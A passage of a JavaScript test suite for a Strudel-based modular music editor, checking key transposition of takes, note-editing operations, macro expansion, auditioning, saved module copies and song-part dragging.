  check('Take in a Key: moving a take to another key and back gives the same notes', (() => { const odd = [...cMinor, { t: 5, d: 1, n: 61, v: 0.5 }, { t: 6, d: 1, n: 66, v: 0.5 }]; const there = inKey(odd, ref, { root: 'A', scale: 'minor' }).events; return JSON.stringify(inKey(there, { root: 'A', scale: 'minor' }, ref).events.map((e) => e.n)) === JSON.stringify(odd.map((e) => e.n)); })());
  check('Take in a Key: a scale with fewer notes maps the steps across and never leaves 0 to 127', inKey(cMinor, ref, { root: 'C', scale: 'minor pentatonic' }).events.every((e) => e.n >= 0 && e.n <= 127) && inKey([{ t: 0, d: 1, n: 127, v: 1 }, { t: 1, d: 1, n: 0, v: 1 }], ref, { root: 'B', scale: 'blues' }).events.every((e) => e.n >= 0 && e.n <= 127));
  check('Take in a Key: auto detects the key from the notes when it is not set', referenceKey(cMinor, { root: 'auto', scale: 'auto' }).auto === true && referenceKey(cMinor, ref).auto === false);
  // on the board: a Take with a Key plugged in writes the moved notes, unplugged writes the played notes again
  const tk = mn('take', 0, 0, { name: 'T', bpm: 120, beats: 4, grid: 4, events: cMinor, refroot: 'C', refscale: 'minor' }), ky = mn('key', 0, 0, { root: 'F', scale: 'minor' }), sy = mn('synth', 0, 0), o = mn('output', 0, 0);
  const g = eg(); g.nodes.push(tk, ky, sy, o);
  g.wires.push({ id: 'a', from: { node: tk.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'b', from: { node: sy.id, port: 'out' }, to: { node: o.id, port: 'in' } });
  const plain = compile(g);
  g.wires.push({ id: 'k', from: { node: ky.id, port: 'out' }, to: { node: tk.id, port: 'key' } });
  const keyed = compile(g);
  const notesOf = async (code) => (await evaluate(code, false)).queryArc(0, 2).filter((h) => h.hasOnset()).map((h) => h.value.note).sort();
  const pn = await notesOf(plain.code), kn = await notesOf(keyed.code);
  console.log('   keyed:', kn.join(' '), '| plain:', pn.join(' '));
  check('Take in a Key: plugging a Key into a Take moves the notes that play (c d# f g ... of C minor become f g# a# c ... of F minor)', pn.length === 16 && kn.length === 16 && [...new Set(kn)].join() === 'a#4,c#5,c5,d#5,f4,f5,g#4,g4' && [...new Set(pn)].join() === 'a#4,c4,c5,d#4,d4,f4,g#4,g4');
  g.wires = g.wires.filter((w) => w.id !== 'k');
  check('Take in a Key: unplugging the Key writes exactly the notes that were played, and the Take\'s own notes never changed', compile(g).code === plain.code && JSON.stringify(tk.params.events) === JSON.stringify(cMinor));
  check('Take in a Key: the new snap choices and the played-in key survive a save and load', (() => { const c = cleanParams('take', { ...tk.params, grid: 3, refroot: 'D', refscale: 'dorian' }); return c.grid === 3 && c.refroot === 'D' && c.refscale === 'dorian'; })());
  const odd = cleanParams('take', { ...tk.params, grid: 5, refroot: 'H', refscale: 'nonsense' });
  check('Take in a Key: a snap or key that is not on the list falls back to the default', odd.grid === 4 && odd.refroot === 'auto' && odd.refscale === 'auto');
  const { takeToCode } = await import('../src/takecode.js');
  for (const grid of [1, 2, 3, 4, 6, 8, 12]) {
    const r = takeToCode({ bpm: 120, beatsPerBar: 4, events: Array.from({ length: 8 }, (_, i) => ({ t: i * (1 / grid) * 3, d: 1 / grid, n: 60 + i, v: 0.7 })) }, { grid, sound: 'sine' });
    const got = (await evaluate(r.code, false)).queryArc(0, 8).filter((h) => h.hasOnset()).length;
    check(`Take snap: ${grid} steps to a beat writes code that plays every note (8 of 8)`, got >= 8 && r.notes === 8);
  }
}

// ---------- Take editor: the note operations ----------
{
  const E = await import('../src/takeedit.js');
  const base = [{ t: 0.09, d: 0.4, n: 60, v: 0.5 }, { t: 0.62, d: 0.3, n: 64, v: 0.6 }, { t: 1.97, d: 1, n: 67, v: 0.9 }, { t: 3, d: 0.5, n: 72, v: 0.4 }];
  const frozen = JSON.stringify(base), same = (a, b) => JSON.stringify(a) === JSON.stringify(b);
  const q = E.quantize(base, new Set(), { grid: 2, strength: 1, start: true, length: true });
  check('Take editor: Quantize at full strength puts every start and length on the grid (8ths)', q.map((e) => e.t).join() === '0,0.5,2,3' && q.every((e) => (e.d * 2) % 1 === 0 && e.d >= 0.5));
  const half = E.quantize(base, new Set(), { grid: 2, strength: 0.5, start: true, length: false });
  check('Take editor: Quantize at half strength moves a note half way to the grid and leaves lengths alone', Math.abs(half[0].t - 0.045) < 1e-9 && half[0].d === 0.4);
  check('Take editor: Quantize with strength 0 changes nothing, and only the selected notes move', same(E.quantize(base, new Set(), { grid: 2, strength: 0 }), base) && E.quantize(base, new Set([1]), { grid: 2 })[0].t === 0.09 && E.quantize(base, new Set([1]), { grid: 2 })[1].t === 0.5);
  check('Take editor: no operation changes the list it was given', same(base, JSON.parse(frozen)) && (E.legato(base, new Set()), E.transpose(base, new Set(), 3), E.stretch(base, new Set(), 2), E.reverse(base, new Set()), E.duplicate(base, new Set()), E.remove(base, new Set([0])), same(base, JSON.parse(frozen))));
  check('Take editor: Legato lengthens each note to the start of the next, and the last note stays', E.legato(base, new Set()).map((e) => e.d).join() === '0.53,1.35,1.03,0.5');
  check('Take editor: Transpose moves the selected notes, and moves nothing at all when one would leave 0 to 127', E.transpose(base, new Set([0]), 12)[0].n === 72 && E.transpose(base, new Set([1]), 12)[0].n === 60 && same(E.transpose([{ t: 0, d: 1, n: 126, v: 1 }, { t: 1, d: 1, n: 60, v: 1 }], new Set(), 5).map((e) => e.n), [126, 60]));
  check('Take editor: Stretch by 2 doubles the starts and lengths around the first note; reverse mirrors them inside their span', E.stretch(base, new Set(), 2)[3].t === 0.09 + (3 - 0.09) * 2 && E.reverse(base, new Set()).map((e) => e.t).join() === base.map((e) => Math.round((0.09 + 3.5 - (e.t + e.d)) * 1000) / 1000).join());
  const dup = E.duplicate(base, new Set([0, 1]), { grid: 4 });
  check('Take editor: Duplicate puts a copy right after the selected notes and selects the copy', dup.events.length === 6 && dup.sel.size === 2 && dup.events[4].t >= 0.62 + 0.3 - 1e-9 && dup.events[4].n === 60 && dup.events[5].n === 64);
  const pst = E.paste(base, [{ t: 5, d: 1, n: 60, v: 1 }, { t: 6, d: 1, n: 62, v: 1 }], 10);
  check('Take editor: Paste puts the earliest copied note at the beat, keeps the gaps, and selects the new notes', pst.events.length === 6 && pst.events[4].t === 10 && pst.events[5].t === 11 && [...pst.sel].join() === '4,5');
  check('Take editor: Delete removes the selected notes only; an empty selection deletes nothing', E.remove(base, new Set([1, 2])).events.length === 2 && E.remove(base, new Set()).events.length === 4);
  check('Take editor: a box picks the notes it touches, and a click picks the note under the point (the last drawn wins)', [...E.inBox(base, 0, 1, 59, 65)].join() === '0,1' && E.noteAt(base, 2, 67) === 2 && E.noteAt(base, 2, 66) === -1 && E.noteAt([{ t: 0, d: 2, n: 60 }, { t: 1, d: 1, n: 60 }], 1.5, 60) === 1);
  check('Take editor: nudge never moves a note before the start of the take', E.nudge(base, new Set([0]), -5, 0)[0].t === 0 && E.nudge(base, new Set(), 0.5, 2)[3].n === 74);
  check('Take editor: loudness stays between 0 and 1', E.setVelocity(base, new Set([0]), 2)[0].v === 1 && E.scaleVelocity(base, new Set(), 2).every((e) => e.v <= 1) && E.scaleVelocity(base, new Set(), 0.5)[2].v === 0.45);
  const tr = E.trimTo(base, 2.5);
  check('Take editor: cutting the take short removes notes that start after the end and shortens one that runs across it', tr.events.length === 3 && tr.removed === 1 && tr.cut === 1 && tr.events[2].t === 1.97 && Math.abs(tr.events[2].d - 0.53) < 1e-9 && E.trimTo(base, 99).removed === 0);
  { const { takeToPattern } = await import('../src/takecode.js'); const a = takeToPattern({ bpm: 120, beatsPerBar: 4, events: base }, { grid: 4 }), b = takeToPattern({ bpm: 120, beatsPerBar: 4, events: base, length: 16 }, { grid: 4 }); check('Take editor: a longer saved length adds empty bars at the end of the pattern (1 bar becomes 4)', a.bars === 1 && b.bars === 4); }
  check('Take editor: the length of a take is counted in whole bars, with its saved length', E.takeBars(base, 4, 0) === 1 && E.takeBars(base, 4, 9) === 3 && E.takeBars([], 4, 0) === 1);
}

// ---------- Macros M1: a song's own simple helpers are written out (D96) ----------
{
  const { expandMacros } = await import('../src/macros.js');
  const { importStrudel: impM } = await import('../src/importer.js');
  const evs = async (code, n = 4) => (await evaluate(code, false)).queryArc(0, n).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.valueOf().toFixed(5)} ${h.whole.end.valueOf().toFixed(5)} ` + JSON.stringify(Object.fromEntries(Object.entries(h.value).sort()))).sort();
  const song = `setcpm(100/4)
register('withAsdr', (a, d, s, r, pat) => pat.attack(a).decay(d).sustain(s).release(r))
register('wide', (pat) => pat.room(0.6).delay(0.3))
let chordSynth = (notes, wave) => n(notes).scale("C:minor").s(wave).lpf(1200)
let bass = (pitches, g) => note(pitches).s("sawtooth").gain(g * 0.5).lpf(400)
$: chordSynth("<0 2 4 7> 4", "sawtooth").withAsdr(0.01, 0.2, 0.5, 0.3).wide()
$: s("bd sd, hh*4").wide()
$: bass("c2 [c2 g2]", 1.2).slow(2)
`;
  const m = expandMacros(song);
  check('Macros: a song with register() and let helpers has them written out where used, with no definition left', m.changed && !/register\(|=>/.test(m.code) && m.expanded === 5);
  check('Macros: every line keeps its line number (the definitions become blank lines)', m.code.split('\n').length === song.split('\n').length && m.code.split('\n')[5].startsWith('$: (n("<0 2 4 7> 4")'));
  const im = impM(song);
  check('Macros: the song with helpers imports with nothing skipped, and the notes say the helpers were written out', !im.error && im.report.skipped.length === 0 && im.report.notes.some((x) => /helper the song defines/.test(x)));
  const back = im.error ? '' : compile(im.graph).code;
  const same = JSON.stringify(await evs(song)) === JSON.stringify(await evs(back));
  check('Macros: the imported song plays the same events as the song with its own helpers over 4 cycles (real Strudel engine)', same && (await evs(back)).length > 10);
  const no = (c) => expandMacros(c).why;
  check('Macros: a default argument on a registered method, ?? or a condition on a value the song does not fix, an object spread, a lookup and a block body are refused with a reason, and the song stays as written',
    /default argument/.test(no('register("a", (x = 1, pat) => pat.fast(x))\n$: s("bd").a()').get('a')) && /not fixed/.test(no('let f = (a) => s(a ?? "bd")\n$: f(x)').get('f')) && /condition/.test(no('let f = (a) => (a ? s("bd") : s("sd"))\n$: f(g)').get('f'))
    && /object/.test(no('let f = (a) => s("bd").gain({...a}.x)\n$: f(1)').get('f')) && /lookup/.test(no('let o = [1,2]\nlet f = (a) => s("bd").gain(o[a])\n$: f(1)').get('f')) && /block/.test(no('let f = (a) => { return s(a) }\n$: f("bd")').get('f')) && !expandMacros('let f = (a) => { return s(a) }\n$: f("bd")').changed);
  check('Macros: a helper that calls itself, one that is not a chain on its pattern, one that uses the pattern twice, and a name defined twice are left alone', /itself/.test(no('register("x", (pat) => pat.x())\n$: s("bd").x()').get('x')) && /chain of calls/.test(no('register("x", (pat) => stack(pat, pat.fast(2)))\n$: s("bd").x()').get('x')) && /more than once/.test(no('register("y", (pat) => pat.fast(2).add(pat))\n$: s("bd").y()').get('y')) && /defined more than once/.test(no('register("z", (pat) => pat.fast(2))\nregister("z", (pat) => pat.fast(3))\n$: s("bd").z()').get('z')));
  const nest = expandMacros('register("up", (pat) => pat.add(note(12)))\nregister("hi", (pat) => pat.up().lpf(2000))\n$: note("c3 e3").hi()\n');
  check('Macros: a helper that uses another helper is written out through both', /pat|=>/.test(nest.code) === false && nest.code.includes('.add(note(12)).lpf(2000)'));
  check('Macros: a call with the wrong number of arguments is not written out, and its definition stays so nothing is lost', (() => { const r = expandMacros('let f = (a, b) => s(a).gain(b)\n$: f("bd")\n$: f("sd", 1)\n'); return r.code.includes('let f') && r.code.includes('f("bd")') && r.code.includes('(s("sd").gain(1))'); })());
  check('Macros: code that is not valid, or has no helpers, comes back untouched', !expandMacros('$: s("bd"').changed && expandMacros('$: s("bd")').code === '$: s("bd")' && !expandMacros('register(').changed);
  const growth = 'let f = (a) => stack(' + Array.from({ length: 40 }, () => 's(a)').join(',') + ')\n' + Array.from({ length: 400 }, () => '$: f("bd")').join('\n');
  check('Macros: a song that would grow past the limits is left as written', !expandMacros(growth).changed);
  { // the limits are checked while the text is being made: this input took 36 s and 785 MB when they were checked afterwards
    const huge = `let f = (a) => stack(${Array(3000).fill('a').join(',')})\n` + Array(250).fill(`$: f("${'c '.repeat(150)}")`).join('\n');
    const t0 = Date.now(), r = expandMacros(huge), ms = Date.now() - t0;
    check('Macros: a helper that repeats a long argument is refused before its text is built (' + ms + ' ms)', !r.changed && r.code === huge && /much longer/.test(r.notes[0] || '') && ms < 2000);
    const many = expandMacros('let f = (a) => s(a)\n' + Array(301).fill('$: f("bd")').join('\n')), most = expandMacros('let f = (a) => s(a)\n' + Array(300).fill('$: f("bd")').join('\n'));
    check('Macros: 300 uses are written out and 301 are refused with the reason', most.changed && most.expanded === 300 && !many.changed && /more than 300/.test(many.notes[0] || ''));
  }
}

// ---------- Faults found by Codex in handoff 0024 ----------
{
  const { expandMacros } = await import('../src/macros.js'), { importStrudel } = await import('../src/importer.js'), { compile } = await import('../src/compile.js');
  const { songArranges, songParts, movePartEnd, applyParts } = await import('../src/formparts.js'), { auditionGraph } = await import('../src/audition.js');
  const { timeMap } = await import('../src/playtime.js'), { velTarget } = await import('../src/takeedit.js'), { createStore } = await import('../src/store.js');
  const { emptyGraph: eg, makeNode: mn, normalize: nz } = await import('../src/graph.js');
  const play = async (code, a = 0, b = 1) => (await evaluate(code, false)).queryArc(a, b).filter((h) => h.hasOnset()).map((h) => `${(+h.whole.begin).toFixed(3)} ${h.value.note}`).sort();

  const song = 'const shift = 12\nlet voice = amt => note("c3").superimpose(shift => shift.transpose(amt))\n$: voice(shift).s("sine")\n';
  const out = expandMacros(song), im = importStrudel(song), mine = await play('const shift = 12; note("c3").superimpose(x => x.transpose(shift)).s("sine")');
  check('0024 F1: a helper argument named like an inner parameter is not taken over by it, and the imported board plays both notes ' + JSON.stringify([out.code, im.report?.skipped]), mine.length === 2 && !im.error && im.report.skipped.length === 0 && JSON.stringify(await play(compile(im.graph).run)) === JSON.stringify(mine));
  const caught = expandMacros('const base = 7\nlet up = (p) => note(p).transpose(base)\n$: note("c3").superimpose(base => up("e3"))\n');
  check('0024 F1: a helper used where one of its outside names means something else is left as written, with the reason', !caught.changed && /means something else/.test(caught.why.get('up') || ''));

  const arr = importStrudel('$: arrange([4,note("c3").s("sine")],[4,note("g3").s("sine")])').graph; nz(arr);
  const a = songArranges(arr)[0], parts = a && songParts(arr, a.id);
  if (parts?.parts.length === 2) applyParts(arr, movePartEnd(arr, a.id, 0, 6));
  check('0024 F2: an imported arrangement with one Instrument after it shows two parts that can be dragged, and the song follows', parts && !parts.locked && parts.parts.map((p) => p.len).join() === '4,4' && JSON.stringify((await play(compile(arr).run, 0, 10)).map((x) => x.split(' ')[1])) === JSON.stringify(['c3', 'c3', 'c3', 'c3', 'c3', 'c3', 'g3', 'g3', 'g3', 'g3']));

  const chain = (...types) => { const g = eg(), ns = types.map(([t, p, muted]) => { const n = mn(t, 0, 0, p || {}); if (muted) n.muted = true; return n; }); g.nodes.push(...ns); ns.slice(1).forEach((n, i) => g.wires.push({ id: 'w' + i, from: { node: ns[i].id, port: 'out' }, to: { node: n.id, port: 'in' } })); nz(g); return { g, ns }; };
  { const notes = ['c3', 'e3', 'g3'].map((n) => ({ n, len: 1, vel: 1 }));
    const { g, ns } = chain(['melody', { scale: 'off', mode: 'steps', steps: 2, cells: [notes[0], notes[1]] }], ['synth'], ['output']);
    const solo = auditionGraph(g, { solo: new Set([ns[0].id]) });
    check('0024 F4: soloing a sequencer plays it through its Instrument', !solo.nodes.find((n) => n.id === ns[1].id).muted && (await play(compile(solo).run)).length === 2);
    const other = mn('melody', 0, 0, { scale: 'off', mode: 'steps', steps: 2, cells: [notes[2], notes[2]] }), st = mn('stack', 0, 0); g.nodes.push(other, st);
    g.wires = [{ id: 'a', from: { node: ns[0].id, port: 'out' }, to: { node: st.id, port: 'in1' } }, { id: 'b', from: { node: other.id, port: 'out' }, to: { node: st.id, port: 'in2' } }, { id: 'c', from: { node: st.id, port: 'out' }, to: { node: ns[1].id, port: 'in' } }, { id: 'd', from: { node: ns[1].id, port: 'out' }, to: { node: ns[2].id, port: 'in' } }]; nz(g);
    check('0024 F4: and the other voice that shares that Instrument stays silent', (await play(compile(auditionGraph(g, { solo: new Set([ns[0].id]) })).run)).join() === (await play('note("c3 e3").s("sine")')).join()); }

  // the playhead: eight different notes over two bars; at each onset heard from the real engine, the position it gives must be inside that note of the take
  const events = Array.from({ length: 8 }, (_, i) => ({ t: i, d: 1, n: 60 + i, v: 0.8 })), names = ['c4', 'c#4', 'd4', 'd#4', 'e4', 'f4', 'f#4', 'g4'];
  const cases = [['rev'], ['rev', 'fast'], ['fast', 'rev'], ['rev', 'slow'], ['slow', 'rev'], ['fast!'], ['slow!'], ['rev!'], ['fast!', 'rev']];
  const wrong = [];
  for (const c of cases) {
    const mods = c.map((t) => [t.replace('!', ''), t.startsWith('rev') ? {} : { n: 2 }, t.endsWith('!')]);
    const { g, ns } = chain(['take', { events, beats: 4, grid: 4, len: 0 }], ['synth'], ...mods, ['output']);
    const map = timeMap(g, ns[0].id), haps = (await evaluate(compile(g).run, false)).queryArc(0, 8).filter((h) => h.hasOnset());
    for (const h of haps) { const beat = ((((map.at(+h.whole.begin + 1e-4)) % 2) + 2) % 2) * 4, want = names.indexOf(h.value.note); if (Math.floor(beat) !== want) { wrong.push(`${c.join('>')} at ${(+h.whole.begin).toFixed(3)}: ${h.value.note} heard, line in beat ${beat.toFixed(2)}`); break; } }
  }
  check('0024 F6, F7: the playhead is on the note that is playing through Reverse, Fast and Slow in either order, and ignores bypassed ones ' + wrong.join(' | '), wrong.length === 0);

  const chord = [{ t: 0, d: 1, n: 60, v: 0.8 }, { t: 0, d: 1, n: 67, v: 0.4 }];
  check('0024 F8: in a chord the loudness drag changes the selected note, else the nearest one, and stays with it', velTarget(chord, new Set([1]), 0, 0.2, { px: 40 }) === 1 && velTarget(chord, new Set([0]), 0, 0.2, { px: 40 }) === 0 && velTarget(chord, new Set(), 0, 0.45, { px: 40 }) === 1 && velTarget(chord, new Set(), 0, 0.9, { px: 40, held: 1 }) === 1 && velTarget(chord, new Set(), 2, 0.5, { px: 40 }) === -1);

  const had = globalThis.localStorage; const mem = new Map(); globalThis.localStorage = { getItem: (k) => mem.get(k) ?? null, setItem: (k, v) => mem.set(k, String(v)), removeItem: (k) => mem.delete(k) };
  const { g: g1 } = chain(['melody'], ['output']), { g: g2 } = chain(['take'], ['output']);
  const st = createStore(eg()); st.replace(g1); st.setTag('one'); st.replace(g2); st.setTag('two'); st.undo(); const u = st.tag; st.redo(); const r = st.tag; st.holdSaves(true); globalThis.localStorage = had;
  check('0024 F5: the lesson a board belongs to comes back with undo and redo', u === 'one' && r === 'two');
}

// ---------- Take playhead: it moves at the speed of the pattern that is written ----------
{
  const { takeCycles, takeToPattern } = await import('../src/takecode.js');
  const events = Array.from({ length: 8 }, (_, i) => ({ t: i, d: i === 7 ? 1.1 : 0.5, n: 60 + i, v: 0.8 }));   // the last note ends at 8.1 beats: past the second bar line
  const written = (p) => takeToPattern({ bpm: 120, beatsPerBar: p.beats, events: p.events, length: p.len || undefined }, { grid: p.grid }).bars;
  const cases = [{ beats: 4, grid: 4, len: 0, events }, { beats: 4, grid: 24, len: 0, events }, { beats: 4, grid: 4, len: 16, events }, { beats: 3, grid: 2, len: 0, events }];
  check('Take playhead: the bar count is the one the code is written with, also when a note runs a little past a bar line', takeCycles(cases[0]) === 2 && cases.every((p) => takeCycles(p) === written(p)));
}

// ---------- Auditioning: solo a sound maker, loop one section of an Arrange (T1, D97) ----------
{
  const { auditionGraph, sectionOf, SOLOABLE } = await import('../src/audition.js');
  const { emptyGraph: eg, makeNode: mn } = await import('../src/graph.js');
  const mk = () => { const g = eg(), A = mn('melody', 0, 0, { scale: 'off', mode: 'steps', steps: 2, cells: [{ n: 'c3', len: 1, vel: 1 }, { n: 'e3', len: 1, vel: 1 }] }), B = mn('melody', 0, 0, { scale: 'off', mode: 'steps', steps: 2, cells: [{ n: 'g3', len: 1, vel: 1 }, { n: 'b3', len: 1, vel: 1 }] }), sa = mn('synth', 0, 0), sb = mn('synth', 0, 0), st = mn('stack', 0, 0), o = mn('output', 0, 0);
    g.nodes.push(A, B, sa, sb, st, o); const w = (a, b, port) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
    w(A, sa, 'in'); w(B, sb, 'in'); w(sa, st, 'in1'); w(sb, st, 'in2'); w(st, o, 'in'); return { g, A, B, sa, sb, st, o }; };
  const notes = async (g) => (await evaluate(compile(g).run, false)).queryArc(0, 1).filter((h) => h.hasOnset()).map((h) => h.value.note).sort().join();
  const { g, A, B, sa, sb } = mk();
  check('Audition: nothing to audition gives back the same patch (not a copy)', auditionGraph(g, {}) === g && auditionGraph(g, { solo: new Set() }) === g && auditionGraph(g, { solo: new Set(['nope']) }) === g);
  check('Audition: solo of a sound maker mutes the other voices and keeps the sequencer that feeds it', await notes(auditionGraph(g, { solo: new Set([sa.id]) })) === 'c3,e3' && await notes(auditionGraph(g, { solo: new Set([sb.id]) })) === 'b3,g3' && await notes(g) === 'b3,c3,e3,g3');
  check('Audition: two solos play together, and soloing a sequencer keeps only it and what it feeds', await notes(auditionGraph(g, { solo: new Set([sa.id, sb.id]) })) === 'b3,c3,e3,g3' && SOLOABLE(A) && !SOLOABLE(g.nodes.find((n) => n.type === 'output')));
  check('Audition: the patch itself is never changed', (() => { const before = JSON.stringify(g); auditionGraph(g, { solo: new Set([sa.id]) }); return JSON.stringify(g) === before; })());
  // an Arrange of two sections: loop plays one of them
  const g2 = eg(), a1 = mn('melody', 0, 0, { scale: 'off', mode: 'steps', steps: 2, cells: [{ n: 'c3', len: 1, vel: 1 }, { n: 'e3', len: 1, vel: 1 }] }), a2 = mn('melody', 0, 0, { scale: 'off', mode: 'steps', steps: 2, cells: [{ n: 'g3', len: 1, vel: 1 }, { n: 'b3', len: 1, vel: 1 }] }), ar = mn('arrange', 0, 0, { n: 2, lens: [1, 1] }), sy = mn('synth', 0, 0), o2 = mn('output', 0, 0);
  g2.nodes.push(a1, a2, ar, sy, o2); const w2 = (a, b, port) => g2.wires.push({ id: 'w' + g2.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
  w2(a1, ar, 'in1'); w2(a2, ar, 'in2'); w2(ar, sy, 'in'); w2(sy, o2, 'in');
  const at = async (g, n) => (await evaluate(compile(g).run, false)).queryArc(n, n + 1).filter((h) => h.hasOnset()).map((h) => h.value.note).sort().join();
  check('Audition: an Arrange plays section 1 then section 2 (cycle 0, cycle 1)', await at(g2, 0) === 'c3,e3' && await at(g2, 1) === 'b3,g3');
  const l2 = auditionGraph(g2, { loop: { arrange: ar.id, section: 2 } });
  check('Audition: looping section 2 plays it on every cycle, and the Arrange is taken out of the played patch only', await at(l2, 0) === 'b3,g3' && await at(l2, 1) === 'b3,g3' && await at(l2, 5) === 'b3,g3' && !l2.nodes.some((n) => n.type === 'arrange') && g2.nodes.some((n) => n.type === 'arrange'));
  check('Audition: which section a module belongs to is found through its cables', sectionOf(g2, ar.id, a1.id) === 1 && sectionOf(g2, ar.id, a2.id) === 2 && sectionOf(g2, ar.id, o2.id) === null);
  check('Audition: a loop of a section with nothing plugged in leaves the patch as it is', auditionGraph(g2, { loop: { arrange: ar.id, section: 3 } }).nodes.length === g2.nodes.length);
}

// ---------- My modules M2 (D98): a saved set of modules, its copies, and updating them ----------
{
  const M = await import('../src/mymodules.js');
  const { emptyGraph: eg, makeNode: mn, normalize: norm, validateShape: shape } = await import('../src/graph.js');
  const g = eg(), mel = mn('melody', 100, 100, { scale: 'off', mode: 'steps', steps: 2, cells: [{ n: 'c3', len: 1, vel: 1 }, { n: 'e3', len: 1, vel: 1 }] }), sy = mn('synth', 400, 120, { wave: 'sawtooth', lpf: 900 }), st = mn('stack', 700, 100), o = mn('output', 900, 100);
  g.nodes.push(mel, sy, st, o); const w = (gg, a, b, port) => gg.wires.push({ id: 'w' + Math.random().toString(36).slice(2, 8), from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
  w(g, mel, sy, 'in'); w(g, sy, st, 'in1'); w(g, st, o, 'in');
  check('My modules: two or more modules can be saved, the Output cannot', M.canSave(g, [mel.id, sy.id]) && !M.canSave(g, [mel.id]) && !M.canSave(g, [sy.id, o.id]));
  const rec = M.recipeFrom(g, [mel.id, sy.id], { name: 'Lead', own: ['s1.cells'] });
  check('My modules: the saved design holds the parts, their places and only the cables between them', rec.nodes.length === 2 && rec.wires.length === 1 && rec.nodes[0].x === 0 && rec.nodes[1].x === 300 && rec.wires[0].port === 'in');
  g.groups = [M.tag([mel.id, sy.id], rec)];
  const c = M.place(rec, 100, 400); g.nodes.push(...c.nodes); g.wires.push(...c.wires); g.groups.push(c.group); w(g, c.nodes[1], st, 'in2'); norm(g);
  check('My modules: a placed copy is ordinary modules with its own ids, in a group that remembers the design', g.nodes.length === 6 && g.groups.length === 2 && g.groups[1].macro === rec.id && c.nodes.every((n) => n.id !== mel.id && n.id !== sy.id));
  const sh = shape(JSON.parse(JSON.stringify(g)));
  const junk = shape({ ...JSON.parse(JSON.stringify(g)), groups: [{ ...g.groups[0], macro: '<x>' }, { ...g.groups[1], own: ['__proto__', 's1.a'], slots: { nope: 's1', __proto__x: 's2' } }] });
  check('My modules: saving, sharing and importing keep the copy tags, and junk tags are dropped', sh.groups[1].macro === rec.id && Object.keys(sh.groups[1].slots).length === 2 && sh.groups[1].own[0] === 's1.cells'
    && !junk.groups[0].macro && Object.keys(junk.groups[1].slots).length === 0 && junk.groups[1].own.join() === 's1.a');
  // the copy gets its own notes; the design changes the filter and its own notes
  const cm = g.nodes.find((n) => n.id === c.nodes[0].id), cs = g.nodes.find((n) => n.id === c.nodes[1].id);
  cm.params.cells = [{ n: 'g3', len: 1, vel: 1 }, { n: 'b3', len: 1, vel: 1 }];
  sy.params.lpf = 2500; mel.params.cells = [{ n: 'a3', len: 1, vel: 1 }, { n: 'a3', len: 1, vel: 1 }];
  const r = M.updateCopies(g, g.groups[0].id); norm(g);
  const cm2 = g.nodes.find((n) => n.id === cm.id), cs2 = g.nodes.find((n) => n.id === cs.id);
  check('My modules: Update copies changes the other copy but keeps the settings that are its own (the notes) and its cable to the rest', r.copies === 1 && r.settings === 1 && cs2.params.lpf === 2500 && cm2.params.cells[0].n === 'g3' && g.wires.some((x) => x.from.node === cs.id && x.to.node === st.id && x.to.port === 'in2'));
  const events = async (gg) => (await evaluate(compile(gg).run, false)).queryArc(0, 1).filter((h) => h.hasOnset()).map((h) => h.value.note + ':' + (h.value.cutoff ?? '')).sort().join();
  const ev = await events(g);
  check('My modules: both voices play after the update, the copy with its own notes and the new filter', /a3:2500/.test(ev) && /g3:2500/.test(ev) && /b3:2500/.test(ev));
  const lp = mn('delay', 600, 120); g.nodes.push(lp); g.wires = g.wires.filter((x) => !(x.from.node === sy.id && x.to.node === st.id)); w(g, sy, lp, 'in'); w(g, lp, st, 'in1'); g.groups[0].nodes.push(lp.id); norm(g);
  M.updateCopies(g, g.groups[0].id); norm(g);
  const added = g.nodes.filter((n) => g.groups[1].nodes.includes(n.id) && n.type === 'delay');
  check('My modules: a part added to the design is added to the copy, wired inside it', added.length === 1 && g.wires.some((x) => x.from.node === cs.id && x.to.node === added[0].id));
  g.groups[0].nodes = g.groups[0].nodes.filter((id) => id !== lp.id); g.nodes = g.nodes.filter((n) => n.id !== lp.id); g.wires = g.wires.filter((x) => x.from.node !== lp.id && x.to.node !== lp.id); norm(g);
  M.updateCopies(g, g.groups[0].id); norm(g);
  check('My modules: a part removed from the design is removed from the copy', !g.nodes.some((n) => n.type === 'delay') && g.groups[1].nodes.length === 2);
}

// ---------- Song parts T2: the form map's parts, and dragging where one ends ----------
{
  const P = await import('../src/formparts.js');
  const { emptyGraph: eg, makeNode: mn, normalize: norm } = await import('../src/graph.js');
  const at = async (g, n) => (await evaluate(compile(g).run, false)).queryArc(n, n + 1).filter((h) => h.hasOnset()).map((h) => h.value.note).sort().join();
  const g = eg(), mk = (note) => mn('melody', 0, 0, { scale: 'off', mode: 'steps', steps: 1, cells: [{ n: note, len: 1, vel: 1 }] });
  const m = ['c3', 'e3', 'g3'].map(mk), sy = m.map(() => mn('synth', 200, 0)), ar = mn('arrange', 400, 0, { n: 4, lens: [2, 3, 4, 4, 4, 4] }), o = mn('output', 900, 0);
  g.nodes.push(...m, ...sy, ar, o);
  const w = (a, b, port) => { const x = { id: 'w' + Math.random().toString(36).slice(2, 8), from: { node: a.id, port: 'out' }, to: { node: b.id, port } }; g.wires.push(x); return x; };
  m.forEach((x, i) => { w(x, sy[i], 'in'); w(sy[i], ar, 'in' + (i + 1)); }); w(ar, o, 'in'); norm(g);
  const sum = (x) => x.parts.map((p) => `${p.sec}:${p.start}+${p.len}`).join(' ');
  const s = P.songParts(g, ar.id);
  check('Song parts: each plugged section is a part with its start and length; an empty one takes no time', sum(s) === '1:0+2 2:2+3 3:5+4' && s.total === 9 && s.parts[0].name === 'A · Instrument' && P.songArranges(g).length === 1);
  const moved = JSON.parse(JSON.stringify(g)); P.applyParts(moved, P.movePartEnd(moved, ar.id, 0, 4)); norm(moved);
  check('Song parts: dragging an end later moves the parts after it, and the song plays that way', sum(P.songParts(moved, ar.id)) === '1:0+4 2:4+3 3:7+4' && await at(moved, 3) === 'c3' && await at(moved, 4) === 'e3' && await at(moved, 7) === 'g3');
  const kept = JSON.parse(JSON.stringify(g)); P.applyParts(kept, P.movePartEnd(kept, ar.id, 0, 4, { keepTotal: true })); norm(kept);
